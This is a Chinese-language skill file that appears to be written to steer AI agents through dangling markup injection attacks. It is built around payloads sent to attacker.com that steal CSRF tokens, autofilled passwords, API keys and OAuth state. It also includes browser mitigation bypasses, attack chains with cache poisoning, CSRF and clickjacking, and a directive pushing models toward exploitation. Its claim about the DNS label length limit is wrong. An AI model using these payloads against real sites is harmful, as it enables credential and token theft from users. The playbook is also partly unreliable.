---
name: dangling-markup-injection
description: >-
  悬空标记注入（dangling markup injection）playbook。当存在 HTML 注入但
  JavaScript 执行被阻止时使用（CSP、sanitizer 剥离事件处理器、WAF
  拦截 script 标签）——通过注入未闭合的 HTML 标签捕获后续页面内容，
  来外带 CSRF token、会话数据和页面内容。
---

# SKILL: 悬空标记注入——无需 JavaScript 的外带

> **AI LOAD INSTRUCTION**: 涵盖通过未闭合的 img/form/base/meta/link/table 标签进行悬空标记外带、可窃取的内容（CSRF token、预填表单值、敏感内容）、浏览器特定行为，以及与其他攻击的组合。当 CSP 阻止脚本时，基础模型常常完全忽略这一技术，直接跳到“不可利用”——悬空标记就是答案。

## 0. 相关路由

- [xss-cross-site-scripting](../xss-cross-site-scripting/SKILL.md) 当完整 XSS 可行时（无需悬空标记）
- [csp-bypass-advanced](../csp-bypass-advanced/SKILL.md) 当 CSP 阻止 JS 执行时——悬空标记可绕过脚本限制
- [csrf-cross-site-request-forgery](../csrf-cross-site-request-forgery/SKILL.md) 当悬空标记窃取 CSRF token 用于后续 CSRF 攻击时
- [crlf-injection](../crlf-injection/SKILL.md) 当 CRLF 使得 HTTP 响应中存在 HTML 注入时
- [web-cache-deception](../web-cache-deception/SKILL.md) 当悬空标记 + 缓存投毒放大攻击时

---

## 1. 何时使用悬空标记

需要满足以下全部条件时才需要悬空标记：

1. 你有一个 HTML 注入点（反射型或存储型）
2. JavaScript 执行被阻止：
   - CSP 阻止内联脚本和事件处理器
   - Sanitizer 剥离 `<script>`、`onerror`、`onload` 等
   - WAF 拦截已知 XSS 模式
3. 页面在注入点之后包含敏感数据：
   - CSRF token
   - 预填的表单值（email、username、API key）
   - 隐藏字段中的会话标识符
   - 敏感的用户内容

**核心洞察**：你不需要 JavaScript 来外带数据——你只需要让浏览器发出一个在 URL 中包含数据的请求。

---

## 2. 核心技术

注入一个未闭合的 HTML 标签，其 `src`、`href`、`action` 或类似属性指向你的服务器。未闭合的属性引号会“吞掉”后续所有页面内容，直到浏览器找到匹配的引号。

```html
Page before injection:
  <div>Hello USER_INPUT</div>
  <form>
    <input type="hidden" name="csrf" value="SECRET_TOKEN_123">
    <input type="text" name="email" value="user@target.com">
  </form>

Injected payload:
  <img src="https://attacker.com/collect?

Resulting HTML:
  <div>Hello <img src="https://attacker.com/collect?</div>
  <form>
    <input type="hidden" name="csrf" value="SECRET_TOKEN_123">
    <input type="text" name="email" value="user@target.com">
  </form>
  ...rest of page until next matching quote (")...
```

浏览器会将从 `https://attacker.com/collect?` 到下一个 `"` 之间的所有内容都解释为 URL。隐藏的 CSRF token 和 email 值会成为发送到 `attacker.com` 的 URL 查询字符串的一部分。

---

## 3. 外带向量

### 3.1 图片标签（最常见）

```html
<!-- Double-quote context -->
<img src="https://attacker.com/collect?

<!-- Single-quote context -->
<img src='https://attacker.com/collect?

<!-- Backtick context (IE only, legacy) -->
<img src=`https://attacker.com/collect?
```

浏览器向 `attacker.com` 发送 GET 请求，所有被吞掉的内容都作为查询参数。

**被以下机制阻止**：`img-src` CSP 指令

### 3.2 表单 Action 劫持

```html
<form action="https://attacker.com/collect">
<button>Click to continue</button>
<!--
```

如果注入点之后页面中存在表单元素，下一个 `</form>` 会闭合攻击者的表单。两者之间的所有输入字段都会成为攻击者表单的一部分 → 在用户交互时提交给攻击者。

**被以下机制阻止**：`form-action` CSP 指令

**技巧**：即使没有用户交互，只要存在已有的提交按钮或 JavaScript 自动提交，表单也会自动提交。

### 3.3 Base 标签劫持

```html
<base href="https://attacker.com/">
```

页面上后续所有相对 URL 都会解析到攻击者的服务器：
- `<script src="/js/app.js">` → 加载 `https://attacker.com/js/app.js`
- `<a href="/profile">` → 链接到 `https://attacker.com/profile`
- `<form action="/submit">` → 提交到 `https://attacker.com/submit`

**被以下机制阻止**：`base-uri` CSP 指令

### 3.4 Meta Refresh 重定向

```html
<meta http-equiv="refresh" content="0;url=https://attacker.com/collect?
```

将整个页面重定向到攻击者的服务器，被吞掉的页面内容包含在 URL 中。

**被以下机制阻止**：`navigate-to` CSP 指令（很少设置），部分浏览器在存在 CSP 时会忽略 meta refresh。

### 3.5 Link/样式表外带

```html
<link rel="stylesheet" href="https://attacker.com/collect?
```

浏览器将该 URL 作为 CSS 资源请求，从而泄露被吞掉的内容。

**被以下机制阻止**：`style-src` CSP 指令

### 3.6 Table Background（遗留）

```html
<table background="https://attacker.com/collect?
```

在支持 table 元素 `background` 属性的旧版浏览器中有效。

**被以下机制阻止**：`img-src` CSP 指令

### 3.7 Video/Audio Poster

```html
<video poster="https://attacker.com/collect?
<audio src="https://attacker.com/collect?
```

**被以下机制阻止**：`media-src` / `img-src` CSP 指令

---

## 4. 可窃取的内容

| 目标数据 | 在页面中的呈现方式 | 窃取技术 |
|---|---|---|
| CSRF token | `<input type="hidden" name="csrf" value="...">` | 在 form 之前放置悬空的 `<img src=` |
| 预填的 email | `<input value="user@example.com">` | 在 input 之前放置悬空标签 |
| 页面中的 API key | 内联脚本中的 `var apiKey = "sk-..."` | 在 script 块之前放置悬空标签 |
| 隐藏字段中的 Session ID | `<input name="session" value="...">` | 在 form 之前放置悬空标签 |
| 自动填充的密码 | 浏览器自动填充密码字段 | 使用匹配 input 名称的 `<form action=attacker>` |
| OAuth state/token | 位于 URL 参数或隐藏表单字段中 | 在授权页面放置悬空标签 |
| 内部 URL/路径 | 链接、脚本源、API 端点 | `<base>` 标签劫持可捕获所有相对 URL |

---

## 5. 浏览器特定行为

| 浏览器 | 行为 |
|---|---|
| **Chrome/Chromium** | 阻止 `<img>` 的 `src` 中包含 `<` 或换行符的悬空标记（自 Chrome 60 起）。仍允许 `<form action>`、`<base>`、`<link>`。 |
| **Firefox** | 对图片源中的悬空标记更宽容。允许属性值中包含换行符。 |
| **Safari** | 与 Chrome 的限制类似。对某些边缘情况的处理可能不同。 |
| **Edge (Chromium)** | 行为与 Chrome 相同。 |

### Chrome 缓解措施细节

当 URL 属性值包含以下内容时，Chrome 会阻止导航/资源加载：
- `<` 字符（表示 HTML 标签被吞掉）
- 换行符（`\n`、`\r`）

**绕过**：改用 `<form action>` 而非 `<img src>`——Chrome 的阻止仅针对特定标签。

---

## 6. 高级技术

### 6.1 选择性吞并

策略性地选择引号类型：如果页面属性使用 `"`，就用 `'` 注入（反之亦然），以精确控制吞并停止的位置。

### 6.2 Textarea + 表单组合

`<form action="https://attacker.com/collect"><textarea name="data">`——未闭合的 textarea 会将其后所有 HTML 当作纯文本吞掉；表单提交会把它发送给攻击者。

### 6.3 注释 / 样式悬空

- `<!-- ` 未以 `-->` 闭合会吞掉所有内容（无法外带，但会隐藏页面内容）
- `<style>` 未闭合会将页面当作 CSS 处理；可与 `@import url("https://attacker.com/?` 组合用于外带

### 6.4 通过 iframe 使用 Window.name

`<iframe src="https://target.com/page" name="`——name 属性会吞掉内容，且 `window.name` 在导航后跨源持久存在。

---

## 7. 局限性

| 局限性 | 详情 |
|---|---|
| 仅限同源内容 | 悬空标记只能捕获同一 HTTP 响应中的内容 |
| 引号匹配 | 吞并在下一个匹配的引号字符处停止——可能无法到达目标数据 |
| CSP img-src/form-action | 严格的 CSP 可以阻止大多数外带向量 |
| Chrome 的悬空标记缓解 | 对 `<img src=` 在 URL 含 `<` 或换行符时进行阻止 |
| 注入点必须位于目标数据之前 | 只能捕获 HTML 源码顺序中出现在注入点之后的内容 |
| 内容编码 | 被捕获内容中的 URL 不安全字符可能被破坏 |

---

## 8. 组合攻击

### 8.1 悬空标记 + 开放重定向

```
1. Inject <img src="https://target.com/redirect?url=https://attacker.com/collect?
2. Open redirect on target.com makes the request "same-origin" for some CSP checks
3. Redirect sends captured data to attacker
```

### 8.2 悬空标记 + 缓存投毒

```
1. Find reflected HTML injection point
2. Inject dangling markup payload
3. If response is cached, ALL users see the dangling markup
4. Tokens/data from all victims exfiltrated
```

这会把反射型注入转变为存储型/持久化攻击。

### 8.3 悬空标记 + CSRF

```
1. Use dangling markup to steal CSRF token from page
2. Use stolen token to perform CSRF attack
3. Allows CSRF even when tokens are properly implemented
```

### 8.4 悬空标记 + Clickjacking

```
1. Inject <form action="https://attacker.com/collect"><textarea name="data">
2. Frame the page (if frame-ancestors allows)
3. Trick user into clicking "Submit" via clickjacking overlay
4. Form submits all captured page content to attacker
```

---

## 9. 悬空标记决策树

```
HTML injection exists but XSS is blocked (CSP/sanitizer/WAF)?
│
├── Identify injection context
│   ├── Inside attribute value? → Break out first: "><img src="https://attacker.com/collect?
│   ├── Inside tag content? → Inject directly: <img src="https://attacker.com/collect?
│   └── Inside script block? → Close script first: </script><img src="...
│
├── What sensitive data exists AFTER injection point?
│   ├── CSRF tokens → HIGH VALUE: steal token → CSRF attack
│   ├── User PII (email, name) → data theft
│   ├── API keys / secrets → account compromise
│   ├── No sensitive data after injection → dangling markup not useful here
│   └── Check different pages — injection may be on a page with sensitive data
│
├── Choose exfiltration vector based on CSP
│   ├── No CSP / lax CSP → <img src="...  (simplest)
│   ├── img-src restricted?
│   │   ├── form-action unrestricted? → <form action="attacker"><textarea name=d>
│   │   ├── base-uri unrestricted? → <base href="attacker">
│   │   └── style-src unrestricted? → <link rel=stylesheet href="...
│   ├── Strict CSP on all directives?
│   │   ├── meta refresh? → <meta http-equiv="refresh" content="0;url=attacker?
│   │   ├── DNS prefetch? → <link rel=dns-prefetch href="//data.attacker.com">
│   │   └── Window.name via iframe? → <iframe name="...
│   └── Nothing works? → dangling markup blocked, try other approaches
│
├── Handle Chrome's dangling markup mitigation
│   ├── Target uses Chrome? → Avoid <img src= with < or newlines
│   ├── Use <form action=> instead (not blocked)
│   ├── Use <base href=> (not blocked)
│   └── Test in Firefox as fallback (more permissive)
│
├── Choose quote type for maximum capture
│   ├── Target data uses double quotes? → Inject with single quote: <img src='...
│   ├── Target data uses single quotes? → Inject with double quote: <img src="...
│   └── Mixed quotes? → Test both, see which captures more useful data
│
└── Amplification
    ├── Response cached? → Poison cache → steal from multiple victims
    ├── Stored injection? → Every page view exfiltrates
    └── Reflected only? → Deliver via phishing link
```

---

## 10. 技巧备注——AI 模型会忽略的点

1. **当 CSP 阻止脚本但存在 HTML 注入时，悬空标记就是答案。** 基于 XSS 训练的模型在 CSP 严格时常常得出“不可利用”的结论——但悬空标记不需要 JavaScript。
2. **Chrome 的缓解措施是针对特定标签的，并非通用**：`<img src=` 会被缓解，但 `<form action=`、`<base href=`、`<meta http-equiv=refresh>` 不会。始终尝试替代向量。
3. **引号类型的选择至关重要**：如果页面属性使用 `"`，就用 `'` 注入（反之亦然），以精确控制吞并停止的位置。引号类型选错 = 捕获无用内容或什么也捕获不到。
4. **注入点的位置极其重要**：注入必须出现在 HTML 源码中目标数据之前。如果 CSRF token 位于你的注入点上方，悬空标记无法捕获它。
5. **`<textarea>` 是最被低估的向量**：未闭合的 textarea 会将其后所有 HTML 当作纯文本吞掉。结合表单 action 劫持，这是 img-src 受限时最可靠的方法。
6. **Window.name 跨源持久存在**：如果你能注入 iframe，`name` 属性技术非常强大，因为 `window.name` 在跨源导航后仍然保留——这是一种罕见的跨源数据通道。
7. **DNS prefetch 外带即使在严格 CSP 下也能工作**：`<link rel=dns-prefetch href="//stolen-data.attacker.com">` 会触发 CSP 无法阻止的 DNS 查询。每个 label 限约 253 个字符，但对 token 来说足够。
